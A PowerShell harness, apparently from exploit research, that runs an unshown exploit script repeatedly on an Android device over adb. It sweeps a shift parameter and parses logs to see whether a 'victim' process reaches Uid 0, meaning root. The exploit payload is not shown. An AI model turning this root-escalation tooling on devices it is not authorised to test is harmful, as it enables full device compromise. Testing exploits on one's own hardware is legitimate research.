# Round 107: stamp-shape sweep.  For each GLK_SHIFT value run the park recipe and
# record three things: did the chain survive, what did the victim's Uid read, and
# what did the stamp line say.  Land (Uid 0) is the goal; everything else is data.
param([int]$PerShift = 3)
$ErrorActionPreference = 'Continue'
$adb = 'adb'
$md5 = '71fb516d2e9d689be283d54757237cd0'

function Wait-Boot {
    for ($i = 0; $i -lt 60; $i++) {
        $d = (& $adb devices 2>$null) -join ' '
        if ($d -match "`tdevice") {
            $b = (& $adb shell getprop sys.boot_completed 2>$null) -join ''
            if ($b -match '1') { Start-Sleep -Seconds 4; return $true }
        }
        Start-Sleep -Seconds 5
    }
    return $false
}

foreach ($shift in @('4', '2', '0')) {
    for ($n = 1; $n -le $PerShift; $n++) {
        if (-not (Wait-Boot)) { Write-Output "shift=$shift run=${n}: device never booted"; break }
        $null = & $adb shell "SHIFT=$shift sh /data/local/tmp/l5_r90like.sh" 2>&1
        Start-Sleep -Seconds 2
        $log = (& $adb shell "cat /data/local/tmp/l5_r123.log 2>/dev/null" 2>$null) -join "`n"
        $uid = [regex]::Matches($log, 'Uid:\[\s*(\d+)\s+(\d+)\s+(\d+)\s+(\d+)') | Select-Object -Last 1
        $stamp = [regex]::Matches($log, 'stamp: [^\r\n]*') | Select-Object -Last 1
        if ($uid) {
            Write-Output ("shift=$shift run=${n}: SURVIVED uid=" + $uid.Groups[1].Value)
            if ($uid.Groups[1].Value -eq '0') { Write-Output "*** L5 ***"; break }
        }
        else {
            Write-Output "shift=$shift run=${n}: chain died"
        }
        if ($stamp) { Write-Output ("    " + $stamp.Value) }
    }
}
